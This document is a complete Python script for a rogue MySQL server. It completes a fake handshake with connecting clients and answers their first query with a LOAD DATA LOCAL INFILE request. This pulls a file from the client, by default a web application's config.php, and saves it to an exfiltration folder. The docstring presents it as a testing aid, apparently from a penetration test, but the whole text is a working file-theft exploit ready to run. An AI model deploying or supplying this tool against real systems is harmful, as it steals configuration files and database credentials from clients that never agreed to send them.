#!/usr/bin/env python3
"""Rogue MySQL server: complete auth, then answer the first COM_QUERY with a
LOAD DATA LOCAL INFILE request to pull a server-side file.

Usage: python3 rogue_mysql.py <port> <remote-path> [outdir]

Works only if the client (a) negotiates CLIENT_LOCAL_FILES and (b) actually
issues a query after connect. PDO connection-tests send COM_QUIT and never
query -> nothing is exfiltrated, which is itself a useful finding.
"""
import socket, struct, sys, os, datetime, threading

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 13306
TARGET = sys.argv[2] if len(sys.argv) > 2 else "/var/www/html/config.php"
OUT = sys.argv[3] if len(sys.argv) > 3 else "mysql_exfil"
os.makedirs(OUT, exist_ok=True)


def log(m):
    line = f"{datetime.datetime.now().isoformat()} {m}"
    print(line, flush=True)
    with open(os.path.join(OUT, "rogue.log"), "a") as f:
        f.write(line + "\n")


def pkt(p, seq):
    return struct.pack("<I", len(p))[:3] + bytes([seq]) + p


def read_pkt(c):
    h = b""
    while len(h) < 4:
        d = c.recv(4 - len(h))
        if not d:
            return None, None
        h += d
    n = h[0] | h[1] << 8 | h[2] << 16
    body = b""
    while len(body) < n:
        d = c.recv(n - len(body))
        if not d:
            break
        body += d
    return h[3], body


def handle(c, a):
    log(f"CONNECT {a}")
    try:
        salt = os.urandom(20)
        caps = 0xFFFF
        hs = b"\x0a5.7.44-log\x00" + struct.pack("<I", 1) + salt[:8] + b"\x00"
        hs += struct.pack("<H", caps & 0xFFFF) + b"\x21" + struct.pack("<H", 2) + struct.pack("<H", caps >> 16)
        hs += bytes([21]) + b"\x00" * 10 + salt[8:20] + b"\x00" + b"mysql_native_password\x00"
        c.sendall(pkt(hs, 0))
        seq, body = read_pkt(c)
        if body is None:
            return
        log(f"auth len={len(body)} tail={body[-40:]!r}")
        c.sendall(pkt(b"\x00\x00\x00\x02\x00\x00\x00", 2))
        for _ in range(3):
            seq, body = read_pkt(c)
            if body is None:
                log("closed without query")
                return
            log(f"pkt seq={seq} len={len(body)} head={body[:60]!r}")
            if body[:1] == b"\x03":  # COM_QUERY
                c.sendall(pkt(b"\xfb" + TARGET.encode(), (seq + 1) & 0xFF))
                data = b""
                while True:
                    s2, b2 = read_pkt(c)
                    if b2 is None or b2 == b"":
                        break
                    data += b2
                log(f"RECEIVED {len(data)} bytes")
                if data:
                    fn = os.path.join(OUT, TARGET.strip("/").replace("/", "_"))
                    with open(fn, "wb") as f:
                        f.write(data)
                    log(f"saved {fn}")
                return
            c.sendall(pkt(b"\x00\x00\x00\x02\x00\x00\x00", (seq + 1) & 0xFF))
    except Exception as e:
        log("ERR " + repr(e)[:160])
    finally:
        try:
            c.close()
        except Exception:
            pass


if __name__ == "__main__":
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", PORT))
    s.listen(20)
    log(f"listening :{PORT} target={TARGET}")
    while True:
        conn, addr = s.accept()
        threading.Thread(target=handle, args=(conn, addr), daemon=True).start()
